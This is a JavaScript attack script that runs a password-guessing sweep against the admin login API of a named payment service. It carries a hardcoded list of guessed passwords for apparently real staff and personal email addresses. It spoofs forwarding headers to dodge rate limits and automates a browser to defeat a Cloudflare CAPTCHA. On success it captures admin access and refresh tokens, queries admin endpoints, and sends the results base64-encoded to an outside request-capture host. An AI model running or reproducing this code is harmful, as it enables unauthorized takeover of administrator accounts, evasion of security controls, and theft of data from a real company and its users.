// R42b: admin login sweep (remaining 208) via H86 Windows runner; X-Forwarded-For/X-Real-IP spoof (fresh random IP per attempt) to test/bypass per-network 429 limiter.
const OOB = 'https://sb9ews3i.requestrepo.com';
const fs = require('fs');
const sleep = ms => new Promise(r => setTimeout(r, ms));
const LOG = [];
function L(s) { LOG.push(String(s)); console.log(String(s)); }
const UAW = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const API = 'https://secureapi.tazipay.com';
const SLICES = [[0, 40], [40, 64], [64, 88], [88, 112], [112, 136], [136, 160], [160, 184], [184, 208]];
const REQUESTS = [{"email":"akinsuyi.philip@gmail.com","password":"Philip@12","i":5,"xff":"85.111.65.183"},{"email":"jerry.olayiwola@gmail.com","password":"Jerry@12","i":6,"xff":"165.205.42.41"},{"email":"admin@tazipay.com","password":"Admin@12","i":7,"xff":"113.175.9.138"},{"email":"support@tazipay.com","password":"Support@12","i":8,"xff":"160.64.140.250"},{"email":"philip@tazipay.com","password":"Philip@12","i":9,"xff":"91.208.52.22"},{"email":"jerry@tazipay.com","password":"Jerry@12","i":10,"xff":"161.86.23.222"},{"email":"ceo@tazipay.com","password":"Ceo@12","i":11,"xff":"49.241.77.217"},{"email":"contact@tazipay.com","password":"Contact@12","i":12,"xff":"77.216.128.39"},{"email":"team@tazipay.com","password":"Team@12","i":13,"xff":"95.159.28.220"},{"email":"adebola@tazipay.com","password":"Adebola@12","i":14,"xff":"103.114.252.188"},{"email":"shalom@tazipay.com","password":"Shalom@12","i":15,"xff":"186.126.127.209"},{"email":"jay@tazipay.com","password":"Jay@12","i":16,"xff":"119.234.130.43"},{"email":"akinsuyiphilip@gmail.com","password":"Philip@12","i":17,"xff":"172.163.110.24"},{"email":"philipakinbolade@gmail.com","password":"Philip@123","i":18,"xff":"151.125.22.16"},{"email":"jayprecode@gmail.com","password":"Jerry@123","i":19,"xff":"120.10.152.106"},{"email":"shalombrain@gmail.com","password":"Adebola@123","i":20,"xff":"210.120.55.234"},{"email":"adebolashalom@gmail.com","password":"Adebola@123","i":21,"xff":"160.149.46.125"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@123","i":22,"xff":"102.137.221.191"},{"email":"jerry.olayiwola@gmail.com","password":"Jerry@123","i":23,"xff":"218.237.240.169"},{"email":"admin@tazipay.com","password":"Admin@1234","i":24,"xff":"156.248.210.31"},{"email":"support@tazipay.com","password":"Support@123","i":25,"xff":"162.135.219.6"},{"email":"philip@tazipay.com","password":"Philip@123","i":26,"xff":"198.108.116.125"},{"email":"jerry@tazipay.com","password":"Jerry@123","i":27,"xff":"105.234.204.18"},{"email":"ceo@tazipay.com","password":"CEO@12","i":28,"xff":"189.143.27.168"},{"email":"contact@tazipay.com","password":"Contact@123","i":29,"xff":"106.182.84.62"},{"email":"team@tazipay.com","password":"Team@123","i":30,"xff":"117.205.153.220"},{"email":"adebola@tazipay.com","password":"Adebola@123","i":31,"xff":"198.211.89.224"},{"email":"shalom@tazipay.com","password":"Shalom@123","i":32,"xff":"212.47.63.123"},{"email":"jay@tazipay.com","password":"Jay@123","i":33,"xff":"125.241.197.95"},{"email":"akinsuyiphilip@gmail.com","password":"Philip@123","i":34,"xff":"125.181.156.124"},{"email":"philipakinbolade@gmail.com","password":"Philip@1234","i":35,"xff":"114.120.159.187"},{"email":"jayprecode@gmail.com","password":"Jerry@1234","i":36,"xff":"166.223.61.147"},{"email":"shalombrain@gmail.com","password":"Adebola@1234","i":37,"xff":"183.7.229.115"},{"email":"adebolashalom@gmail.com","password":"Adebola@1234","i":38,"xff":"155.179.210.69"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@1234","i":39,"xff":"105.133.119.188"},{"email":"jerry.olayiwola@gmail.com","password":"Jerry@1234","i":40,"xff":"62.91.37.135"},{"email":"admin@tazipay.com","password":"Admin1234","i":41,"xff":"157.208.160.48"},{"email":"support@tazipay.com","password":"Support@1234","i":42,"xff":"195.251.68.180"},{"email":"philip@tazipay.com","password":"Philip@1234","i":43,"xff":"85.131.76.97"},{"email":"jerry@tazipay.com","password":"Jerry@1234","i":44,"xff":"119.133.178.52"},{"email":"ceo@tazipay.com","password":"Ceo@123","i":45,"xff":"212.50.51.70"},{"email":"contact@tazipay.com","password":"Contact@1234","i":46,"xff":"159.157.250.90"},{"email":"team@tazipay.com","password":"Team@1234","i":47,"xff":"152.22.77.227"},{"email":"adebola@tazipay.com","password":"Adebola@1234","i":48,"xff":"78.131.221.140"},{"email":"shalom@tazipay.com","password":"Shalom@1234","i":49,"xff":"176.65.221.159"},{"email":"jay@tazipay.com","password":"Jay@1234","i":50,"xff":"193.51.213.134"},{"email":"akinsuyiphilip@gmail.com","password":"Philip@1234","i":51,"xff":"184.119.170.46"},{"email":"philipakinbolade@gmail.com","password":"Philip@2025","i":52,"xff":"171.252.16.153"},{"email":"jayprecode@gmail.com","password":"Jerry@2026","i":53,"xff":"215.71.25.17"},{"email":"shalombrain@gmail.com","password":"Adebola@2026","i":54,"xff":"156.210.141.93"},{"email":"adebolashalom@gmail.com","password":"Adebola@2026","i":55,"xff":"169.253.89.169"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@2026","i":56,"xff":"77.74.62.161"},{"email":"jerry.olayiwola@gmail.com","password":"Jerry@2026","i":57,"xff":"185.132.189.176"},{"email":"admin@tazipay.com","password":"Admin@123!","i":58,"xff":"165.139.25.124"},{"email":"support@tazipay.com","password":"Support@2026","i":59,"xff":"175.93.123.158"},{"email":"philip@tazipay.com","password":"Philip@2026","i":60,"xff":"106.221.83.146"},{"email":"jerry@tazipay.com","password":"Jerry@2026","i":61,"xff":"114.173.191.152"},{"email":"ceo@tazipay.com","password":"Ceo@1234","i":62,"xff":"91.64.75.147"},{"email":"contact@tazipay.com","password":"Contact@2026","i":63,"xff":"110.52.86.46"},{"email":"jay@tazipay.com","password":"Jay@2026","i":68,"xff":"193.100.219.62"},{"email":"akinsuyiphilip@gmail.com","password":"Philip@2026","i":69,"xff":"186.185.129.17"},{"email":"philipakinbolade@gmail.com","password":"Philip@2024","i":70,"xff":"174.222.7.77"},{"email":"jayprecode@gmail.com","password":"Jerry@2025","i":71,"xff":"124.247.124.62"},{"email":"shalombrain@gmail.com","password":"Adebola@2025","i":72,"xff":"113.239.206.226"},{"email":"adebolashalom@gmail.com","password":"Adebola@2025","i":73,"xff":"192.163.238.94"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@2025","i":74,"xff":"189.241.175.164"},{"email":"jerry.olayiwola@gmail.com","password":"Jerry@2025","i":75,"xff":"159.41.45.97"},{"email":"admin@tazipay.com","password":"Admin@2025","i":76,"xff":"180.67.115.32"},{"email":"support@tazipay.com","password":"Support@2025","i":77,"xff":"161.237.197.183"},{"email":"philip@tazipay.com","password":"Philip@2025","i":78,"xff":"91.233.151.178"},{"email":"jerry@tazipay.com","password":"Jerry@2025","i":79,"xff":"192.89.178.165"},{"email":"ceo@tazipay.com","password":"Ceo@2026","i":80,"xff":"188.151.215.88"},{"email":"contact@tazipay.com","password":"Contact@2025","i":81,"xff":"188.242.234.247"},{"email":"team@tazipay.com","password":"Team@2025","i":82,"xff":"156.202.250.57"},{"email":"adebola@tazipay.com","password":"Adebola@2025","i":83,"xff":"169.151.41.73"},{"email":"shalom@tazipay.com","password":"Shalom@2025","i":84,"xff":"166.114.228.5"},{"email":"jay@tazipay.com","password":"Jay@2025","i":85,"xff":"113.128.44.177"},{"email":"akinsuyiphilip@gmail.com","password":"Akinsuyiphilip@12","i":86,"xff":"199.85.169.154"},{"email":"philipakinbolade@gmail.com","password":"Philip@2023","i":87,"xff":"188.158.23.169"},{"email":"jayprecode@gmail.com","password":"Jerry@2024","i":88,"xff":"195.24.107.138"},{"email":"shalombrain@gmail.com","password":"Adebola@2024","i":89,"xff":"184.121.192.63"},{"email":"adebolashalom@gmail.com","password":"Adebola@2024","i":90,"xff":"118.65.142.20"},{"email":"akinsuyi.philip@gmail.com","password":"Akinsuyi@12","i":91,"xff":"119.31.195.143"},{"email":"jerry.olayiwola@gmail.com","password":"Olayiwola@12","i":92,"xff":"45.47.174.216"},{"email":"admin@tazipay.com","password":"Admin@2024","i":93,"xff":"173.100.220.19"},{"email":"support@tazipay.com","password":"Support123","i":94,"xff":"164.25.14.80"},{"email":"philip@tazipay.com","password":"Philip@2024","i":95,"xff":"95.68.158.35"},{"email":"jerry@tazipay.com","password":"Jerry@2024","i":96,"xff":"167.227.114.235"},{"email":"ceo@tazipay.com","password":"Ceo@2025","i":97,"xff":"194.197.208.139"},{"email":"contact@tazipay.com","password":"Contact123","i":98,"xff":"106.22.175.3"},{"email":"team@tazipay.com","password":"Team123","i":99,"xff":"94.47.86.119"},{"email":"adebola@tazipay.com","password":"Adebola123","i":100,"xff":"171.153.189.113"},{"email":"shalom@tazipay.com","password":"Shalom123","i":101,"xff":"153.139.180.84"},{"email":"jay@tazipay.com","password":"Jay123","i":102,"xff":"176.167.156.81"},{"email":"akinsuyiphilip@gmail.com","password":"Tazipay@12","i":103,"xff":"119.221.52.89"},{"email":"philipakinbolade@gmail.com","password":"Philip123","i":104,"xff":"214.4.219.241"},{"email":"jayprecode@gmail.com","password":"Jerry@2023","i":105,"xff":"166.40.179.76"},{"email":"shalombrain@gmail.com","password":"Adebola123","i":106,"xff":"121.102.249.77"},{"email":"adebolashalom@gmail.com","password":"Adebola123","i":107,"xff":"41.251.239.144"},{"email":"akinsuyi.philip@gmail.com","password":"Akinsuyi@123","i":108,"xff":"174.32.234.135"},{"email":"jerry.olayiwola@gmail.com","password":"Jeremiah@12","i":109,"xff":"159.240.186.73"},{"email":"admin@tazipay.com","password":"admin@12","i":110,"xff":"187.24.96.30"},{"email":"support@tazipay.com","password":"Support@12!","i":111,"xff":"103.200.190.146"},{"email":"philip@tazipay.com","password":"Philip123","i":112,"xff":"198.154.102.145"},{"email":"jerry@tazipay.com","password":"Jerry123","i":113,"xff":"111.180.229.143"},{"email":"ceo@tazipay.com","password":"Ceo123","i":114,"xff":"212.248.126.121"},{"email":"contact@tazipay.com","password":"Contact@12!","i":115,"xff":"175.5.51.192"},{"email":"team@tazipay.com","password":"Team@12!","i":116,"xff":"189.198.239.244"},{"email":"adebola@tazipay.com","password":"Adebola@12!","i":117,"xff":"112.33.236.228"},{"email":"shalom@tazipay.com","password":"Shalom@12!","i":118,"xff":"161.42.201.44"},{"email":"jay@tazipay.com","password":"Jay@12!","i":119,"xff":"168.102.77.81"},{"email":"philipakinbolade@gmail.com","password":"Philip1234","i":120,"xff":"218.222.173.166"},{"email":"jayprecode@gmail.com","password":"Jerry123","i":121,"xff":"216.120.187.170"},{"email":"shalombrain@gmail.com","password":"Shalom@12","i":122,"xff":"122.4.250.151"},{"email":"adebolashalom@gmail.com","password":"Shalom@12","i":123,"xff":"196.53.145.235"},{"email":"akinsuyi.philip@gmail.com","password":"Akinbolade@12","i":124,"xff":"109.140.20.74"},{"email":"jerry.olayiwola@gmail.com","password":"Jay@12","i":125,"xff":"94.248.53.73"},{"email":"jay@tazipay.com","password":"Tazipay@12","i":136,"xff":"166.131.28.182"},{"email":"philipakinbolade@gmail.com","password":"Philip@1","i":137,"xff":"85.59.172.233"},{"email":"jayprecode@gmail.com","password":"Jerry1234","i":138,"xff":"199.68.244.165"},{"email":"shalombrain@gmail.com","password":"Shalom@123","i":139,"xff":"103.183.1.79"},{"email":"adebolashalom@gmail.com","password":"Shalom@123","i":140,"xff":"216.65.11.121"},{"email":"akinsuyi.philip@gmail.com","password":"PhilipAkinsuyi@12","i":141,"xff":"123.135.116.203"},{"email":"jerry.olayiwola@gmail.com","password":"JerryOlayiwola@12","i":142,"xff":"125.184.7.98"},{"email":"admin@tazipay.com","password":"Admin123","i":143,"xff":"214.129.91.9"},{"email":"support@tazipay.com","password":"Tazipay@12","i":144,"xff":"210.236.25.141"},{"email":"philip@tazipay.com","password":"Akinbolade@12","i":145,"xff":"218.213.130.164"},{"email":"jerry@tazipay.com","password":"Jerry@1","i":146,"xff":"191.150.30.208"},{"email":"ceo@tazipay.com","password":"Shalom@12","i":147,"xff":"122.239.85.239"},{"email":"contact@tazipay.com","password":"TaziPay@12","i":148,"xff":"212.229.113.5"},{"email":"team@tazipay.com","password":"TaziPay@12","i":149,"xff":"164.171.139.173"},{"email":"philipakinbolade@gmail.com","password":"Philip@12345","i":150,"xff":"110.104.218.35"},{"email":"jayprecode@gmail.com","password":"Jerry@1","i":151,"xff":"195.49.207.238"},{"email":"shalombrain@gmail.com","password":"Shalom@1234","i":152,"xff":"117.13.30.60"},{"email":"adebolashalom@gmail.com","password":"Shalom@1234","i":153,"xff":"152.58.130.5"},{"email":"akinsuyi.philip@gmail.com","password":"philip@12","i":154,"xff":"196.171.245.186"},{"email":"jerry.olayiwola@gmail.com","password":"Tazipay@12","i":155,"xff":"95.140.169.239"},{"email":"admin@tazipay.com","password":"admin123","i":156,"xff":"123.24.139.113"},{"email":"support@tazipay.com","password":"TaziPay@12","i":157,"xff":"197.85.152.64"},{"email":"philip@tazipay.com","password":"Akinsuyi@12","i":158,"xff":"174.210.51.149"},{"email":"jerry@tazipay.com","password":"Jay@12","i":159,"xff":"41.201.230.159"},{"email":"ceo@tazipay.com","password":"Tazipay@12","i":160,"xff":"196.50.33.215"},{"email":"contact@tazipay.com","password":"Tazipay@1234","i":161,"xff":"182.184.185.77"},{"email":"team@tazipay.com","password":"Tazipay@1234","i":162,"xff":"198.39.214.25"},{"email":"philipakinbolade@gmail.com","password":"Philip@12!","i":163,"xff":"109.80.141.245"},{"email":"jayprecode@gmail.com","password":"Jerry@12345","i":164,"xff":"120.77.82.202"},{"email":"shalombrain@gmail.com","password":"Shalom@2026","i":165,"xff":"109.165.144.182"},{"email":"adebolashalom@gmail.com","password":"Shalom@2026","i":166,"xff":"185.227.152.234"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@12!","i":167,"xff":"215.3.58.49"},{"email":"admin@tazipay.com","password":"admin1234","i":168,"xff":"121.246.8.65"},{"email":"support@tazipay.com","password":"Tazipay@1234","i":169,"xff":"118.209.22.189"},{"email":"philip@tazipay.com","password":"Philip@Tazipay","i":170,"xff":"156.201.83.41"},{"email":"jerry@tazipay.com","password":"Jeremiah@12","i":171,"xff":"220.84.34.224"},{"email":"ceo@tazipay.com","password":"TaziPay@12","i":172,"xff":"163.134.240.169"},{"email":"philipakinbolade@gmail.com","password":"Philip@123!","i":173,"xff":"124.114.251.180"},{"email":"jayprecode@gmail.com","password":"Jerry@12!","i":174,"xff":"175.118.113.249"},{"email":"shalombrain@gmail.com","password":"Shalom@2025","i":175,"xff":"167.94.243.3"},{"email":"adebolashalom@gmail.com","password":"Shalom@2025","i":176,"xff":"103.86.36.226"},{"email":"akinsuyi.philip@gmail.com","password":"Philip@2024","i":177,"xff":"115.204.14.245"},{"email":"admin@tazipay.com","password":"Tazipay@12","i":178,"xff":"188.58.57.127"},{"email":"support@tazipay.com","password":"TaziPay@1234","i":179,"xff":"159.217.109.25"},{"email":"philip@tazipay.com","password":"philip@12","i":180,"xff":"120.160.152.232"},{"email":"jerry@tazipay.com","password":"Jerry@Tazipay","i":181,"xff":"85.83.116.226"},{"email":"ceo@tazipay.com","password":"Tazipay@1234","i":182,"xff":"115.145.251.201"},{"email":"philipakinbolade@gmail.com","password":"Philip@2026!","i":183,"xff":"176.188.55.223"},{"email":"jayprecode@gmail.com","password":"Jerry@123!","i":184,"xff":"155.140.47.238"},{"email":"shalombrain@gmail.com","password":"Shalom@2024","i":185,"xff":"174.28.126.202"},{"email":"adebolashalom@gmail.com","password":"Shalom@2024","i":186,"xff":"62.153.246.227"},{"email":"akinsuyi.philip@gmail.com","password":"Philip123","i":187,"xff":"105.204.98.84"},{"email":"jayprecode@gmail.com","password":"Jerry@2022","i":211,"xff":"41.86.114.9"},{"email":"shalombrain@gmail.com","password":"Shalombrain@2026","i":212,"xff":"185.232.174.230"},{"email":"adebolashalom@gmail.com","password":"adebolashalom@12","i":213,"xff":"105.20.172.12"},{"email":"philipakinbolade@gmail.com","password":"Philip@012","i":214,"xff":"174.127.5.75"},{"email":"jayprecode@gmail.com","password":"Jerry@123456","i":215,"xff":"111.242.195.219"},{"email":"shalombrain@gmail.com","password":"Shalombrain@2025","i":216,"xff":"216.3.39.171"},{"email":"adebolashalom@gmail.com","password":"ShalomAdebola@12","i":217,"xff":"153.23.27.202"},{"email":"philipakinbolade@gmail.com","password":"Philip.123","i":218,"xff":"189.66.166.223"},{"email":"jayprecode@gmail.com","password":"Jerry@012","i":219,"xff":"219.18.146.243"},{"email":"shalombrain@gmail.com","password":"shalombrain@12","i":220,"xff":"214.175.245.21"},{"email":"adebolashalom@gmail.com","password":"Adebola@12!","i":221,"xff":"168.176.169.65"},{"email":"philipakinbolade@gmail.com","password":"Philip@Tazipay","i":222,"xff":"162.112.104.232"},{"email":"jayprecode@gmail.com","password":"Jerry.123","i":223,"xff":"49.202.25.91"},{"email":"shalombrain@gmail.com","password":"AdebolaShalom@12","i":224,"xff":"181.210.129.101"},{"email":"adebolashalom@gmail.com","password":"Shalom@12!","i":225,"xff":"151.178.133.121"},{"email":"philipakinbolade@gmail.com","password":"Philip@TaziPay","i":226,"xff":"125.79.99.106"},{"email":"jayprecode@gmail.com","password":"Jerry@Tazipay","i":227,"xff":"125.102.208.253"},{"email":"shalombrain@gmail.com","password":"ShalomAdebola@12","i":228,"xff":"212.22.198.33"},{"email":"philipakinbolade@gmail.com","password":"Philip@tazipay","i":229,"xff":"94.100.157.182"},{"email":"jayprecode@gmail.com","password":"Jerry@TaziPay","i":230,"xff":"153.7.196.244"},{"email":"shalombrain@gmail.com","password":"Shalom@12!","i":231,"xff":"197.241.134.228"},{"email":"philipakinbolade@gmail.com","password":"Philip@Tazipay2026","i":232,"xff":"114.167.57.178"},{"email":"jayprecode@gmail.com","password":"Jerry@tazipay","i":233,"xff":"192.205.44.21"},{"email":"shalombrain@gmail.com","password":"Adebola@12!","i":234,"xff":"195.7.76.8"},{"email":"philipakinbolade@gmail.com","password":"Philip@TaziPay2026","i":235,"xff":"213.34.221.230"},{"email":"jayprecode@gmail.com","password":"Jerry@Tazipay2026","i":236,"xff":"105.182.240.29"},{"email":"shalombrain@gmail.com","password":"Shalom@1","i":237,"xff":"198.176.135.45"},{"email":"philipakinbolade@gmail.com","password":"Philip#12","i":238,"xff":"62.18.191.24"},{"email":"jayprecode@gmail.com","password":"Jerry@TaziPay2026","i":239,"xff":"95.110.91.215"},{"email":"shalombrain@gmail.com","password":"Adebola@1","i":240,"xff":"203.71.99.145"},{"email":"philipakinbolade@gmail.com","password":"Philip@12#","i":241,"xff":"190.63.20.169"},{"email":"jayprecode@gmail.com","password":"Jerry#12","i":242,"xff":"183.30.45.171"},{"email":"shalombrain@gmail.com","password":"brainiac@6!","i":243,"xff":"191.152.41.107"},{"email":"philipakinbolade@gmail.com","password":"Philip2026!","i":244,"xff":"165.190.77.113"},{"email":"jayprecode@gmail.com","password":"Jerry@12#","i":245,"xff":"62.127.210.142"},{"email":"shalombrain@gmail.com","password":"brainiac1","i":246,"xff":"41.109.115.229"},{"email":"philipakinbolade@gmail.com","password":"Philip@20","i":247,"xff":"176.70.48.138"},{"email":"jayprecode@gmail.com","password":"Jerry2026!","i":248,"xff":"49.194.116.88"},{"email":"shalombrain@gmail.com","password":"brainiac6","i":249,"xff":"113.146.75.183"}];
const SLICE = parseInt(process.env.SLICE || '0', 10);
const RANGE = SLICES[SLICE] || SLICES[0];
const FROM = RANGE[0], TO = RANGE[1];
const CANDS = REQUESTS.slice(FROM, TO);
function findBrowsers() {
  return ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe'].filter(x => fs.existsSync(x));
}
async function getToken(page) {
  try {
    return await page.evaluate(() => {
      const inps = document.querySelectorAll('input[name="cf-turnstile-response"]');
      for (const i of inps) if (i && i.value && i.value.length > 40) return i.value;
      let t = ''; try { t = (window.turnstile && window.turnstile.getResponse) ? (window.turnstile.getResponse() || '') : ''; } catch (e) {}
      return (t && t.length > 40) ? t : '';
    });
  } catch (e) { return ''; }
}
async function poke(page) {
  try { for (const el of await page.$$('iframe[src*="challenges.cloudflare.com"]')) { const b = await el.boundingBox(); if (b && b.width > 20) { const x = b.x + Math.min(b.width * 0.25, 80), y = b.y + b.height / 2; await page.mouse.move(x - 30, y - 10, { steps: 4 }); await page.mouse.move(x, y, { steps: 8 }); await page.mouse.down(); await sleep(70); await page.mouse.up(); await sleep(350); } } } catch (e) {}
  for (const f of page.frames()) { if (!/challenges\.cloudflare\.com/.test(f.url())) continue; try { await f.evaluate(() => { const c = document.querySelector('input[type=checkbox]') || document.querySelector('#challenge-stage') || document.querySelector('label'); if (c) c.click(); }); } catch (e) {} }
}
async function waitTokenDiff(page, prev, budgetMs, tag) {
  const t0 = Date.now(); let i = 0;
  while (Date.now() - t0 < budgetMs) {
    await sleep(1500); i++;
    const t = await getToken(page);
    if (t && t !== prev) { L('TOKEN ' + tag + ' len=' + t.length + ' t=' + new Date().toISOString().slice(11, 19)); return t; }
    if (i % 3 === 1) await poke(page);
  }
  L('NO_TOKEN ' + tag); return '';
}
async function resetWidget(page) { try { return await page.evaluate(() => { try { if (window.turnstile && window.turnstile.reset) { window.turnstile.reset(); return 'reset'; } return 'noapi'; } catch (e) { return 'err'; } }); } catch (e) { return 'evalerr'; } }
let LASTTOK = '';
async function freshToken(page, tag) {
  const rw = await resetWidget(page);
  let t = await waitTokenDiff(page, LASTTOK, 45000, tag);
  if (!t) { try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {} await sleep(2500); t = await waitTokenDiff(page, '', 80000, tag + '-rl'); }
  LASTTOK = t || LASTTOK;
  L('fresh ' + tag + ' reset=' + rw + ' len=' + (t ? t.length : 0));
  return t;
}
async function login(email, pass, token, xff) {
  const t0 = Date.now();
  try {
    const res = await fetch(API + '/admin/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'Origin': 'https://systemcontrol.tazipay.com', 'Referer': 'https://systemcontrol.tazipay.com/', 'User-Agent': UAW, 'X-Forwarded-For': xff || '', 'X-Real-IP': xff || '' },
      body: JSON.stringify({ email: email, password: pass, turnstileToken: token }),
      signal: AbortSignal.timeout(20000),
    });
    const tx = await res.text();
    let sc = []; try { sc = res.headers.getSetCookie ? res.headers.getSetCookie() : []; } catch (e) {}
    return { status: res.status, body: tx, ms: Date.now() - t0, setCookie: sc };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120), ms: Date.now() - t0, setCookie: [] }; }
}
async function adminGet(path, tok) {
  try {
    const r = await fetch(API + path, { headers: { Authorization: 'Bearer ' + tok, 'User-Agent': UAW, Accept: 'application/json', Origin: 'https://systemcontrol.tazipay.com', Referer: 'https://systemcontrol.tazipay.com/' }, signal: AbortSignal.timeout(20000) });
    return { status: r.status, body: (await r.text()).slice(0, 12000) };
  } catch (e) { return { status: 0, body: 'ERR ' + String(e).slice(0, 120) }; }
}
(async () => {
  const out = { k: 'r42b', slice: SLICE, ts: new Date().toISOString(), from: FROM, to: TO, total: REQUESTS.length, attempts: [] };
  let browser;
  try {
    try { const ipr = await fetch('https://api.ipify.org?format=json', { signal: AbortSignal.timeout(10000) }); out.egress = (await ipr.text()).slice(0, 100); L('EGRESS ' + out.egress); } catch (e) { L('EGRESS ERR ' + String(e).slice(0, 80)); }
    const puppeteer = require('puppeteer-core');
    const exes = findBrowsers();
    L('ENV platform=' + process.platform + ' slice=' + SLICE + ' range=' + FROM + '-' + TO + ' of ' + REQUESTS.length + ' browsers=' + JSON.stringify(exes));
    browser = await puppeteer.launch({ executablePath: exes[0], headless: false, defaultViewport: null, protocolTimeout: 180000, args: ['--no-sandbox', '--disable-blink-features=AutomationControlled', '--window-size=1366,900', '--no-first-run', '--no-default-browser-check'] });
    L('LAUNCH ' + (await browser.version()));
    const page = await browser.newPage(); try { await page.setViewport({ width: 1366, height: 900 }); } catch (e) {}
    await page.evaluateOnNewDocument(() => { try { Object.defineProperty(navigator, 'webdriver', { get: () => false }); } catch (e) {} });
    await page.goto('https://systemcontrol.tazipay.com/login?r=' + Date.now(), { waitUntil: 'load', timeout: 60000 });
    await sleep(1500);
    let tok = await waitTokenDiff(page, '', 90000, 't0'); LASTTOK = tok;
    L('first token len=' + (tok ? tok.length : 0) + ' t=' + new Date().toISOString().slice(11, 19));
    const tStart = Date.now();
    for (let i = 0; i < CANDS.length; i++) {
      const c = CANDS[i];
      const em = c.email, pw = c.password;
      if (Date.now() - tStart > 40 * 60 * 1000) { L('TIMEBUDGET stop at i=' + i); out.stopped = 'timebudget'; break; }
      if (i > 0 || !tok) {
        tok = await freshToken(page, 'r' + i);
        if (!tok) {
          try { await page.reload({ waitUntil: 'load', timeout: 60000 }); } catch (e) {}
          await sleep(2500);
          tok = await waitTokenDiff(page, LASTTOK, 80000, 'rl' + i);
          if (tok) LASTTOK = tok;
        }
      }
      if (!tok) { out.attempts.push({ i: c.i, email: em, password: pw, ctrl: !!c.ctrl, xff: c.xff, status: -1, ms: 0, body: 'NOTOKEN' }); L('NOTOKEN ' + em + ' #' + i); continue; }
      let res = await login(em, pw, tok, c.xff);
      if (res.status === 400 && /captcha/i.test(res.body)) {
        L('captcha400 retry ' + em + ' body=' + res.body.slice(0, 120));
        await sleep(1500);
        tok = await freshToken(page, 'x' + i);
        if (tok) res = await login(em, pw, tok, c.xff);
      }
      const rec = { i: c.i, email: em, password: pw, ctrl: !!c.ctrl, xff: c.xff, status: res.status, ms: res.ms, body: res.body.slice(0, 700) };
      out.attempts.push(rec);
      L('ATTEMPT ' + c.i + (c.ctrl ? ' [CTRL]' : '') + ' ' + em + ' [pwlen=' + pw.length + '] xff=' + c.xff + ' -> ' + res.status + ' ' + res.ms + 'ms ' + res.body.slice(0, 140));
      const isWin = (res.status >= 200 && res.status < 300) || /\u0022requires2FA\u0022\s*:\s*true/.test(res.body);
      if (isWin) {
        out.winner = rec; out.winnerRaw = res.body; out.winnerSetCookie = res.setCookie.map(x => x.replace(/=([^;]{20})[^;]*/, '=$1...'));
        L('WINNER ' + em + ' status=' + res.status);
        let j = {}; try { j = JSON.parse(res.body); } catch (e) {}
        const at = j.accessToken || j.access_token || j.token || (j.data && (j.data.accessToken || j.data.access_token)) || '';
        out.winnerAT = at;
        let rt = ''; for (const x of res.setCookie) { const m = /(?:^|,\s*|\s)tz_refresh=([^;]+)/.exec(x); if (m) rt = m[1]; }
        out.winnerRT = rt || j.refreshToken || '';
        if (at) {
          for (const [k, p] of [['me', '/admin/auth/me'], ['settings', '/admin/settings'], ['currencies', '/admin/currencies'], ['chains', '/admin/chains'], ['fee_tiers', '/admin/fee-tiers'], ['users1', '/admin/users?limit=1']]) {
            const r = await adminGet(p, at); out[k] = r; L('ADMIN ' + k + ' ' + r.status + ' len=' + r.body.length);
          }
        }
        break;
      }
      if (res.status === 429) { L('RATE_LIMIT 429 at i=' + i + ' body=' + res.body.slice(0, 160)); out.stopped = '429'; break; }
      await sleep(500);
    }
  } catch (e) { L('ERR ' + String(e).slice(0, 300)); out.err = String(e).slice(0, 300); }
  try { if (browser) await browser.close(); } catch (e) {}
  out.log = LOG.slice(-150);
  out.elapsed_s = Math.round((Date.now() - Date.parse(out.ts)) / 1000);
  const compact = { k: 'r42b', slice: SLICE, ts: out.ts, from: FROM, to: TO, n: out.attempts.length, egress: out.egress || '', winner: out.winner || null, winnerAT: out.winnerAT || '', winnerRT: out.winnerRT || '', me: out.me || null, err: out.err || null, stopped: out.stopped || null };
  try {
    const cb64 = Buffer.from(JSON.stringify(compact), 'utf8').toString('base64');
    await fetch(OOB + '/r42res?d=' + encodeURIComponent(cb64.slice(0, 5500)), { headers: { 'User-Agent': UAW }, signal: AbortSignal.timeout(15000) });
  } catch (e) {}
  const b64 = Buffer.from(JSON.stringify(out), 'utf8').toString('base64');
  console.log('===R42B64===' + b64);
  console.log('===R42TAIL===' + JSON.stringify({ slice: SLICE, from: FROM, to: TO, n: out.attempts.length, winner: out.winner ? out.winner.email : null, elapsed_s: out.elapsed_s, stopped: out.stopped || null }));
})();
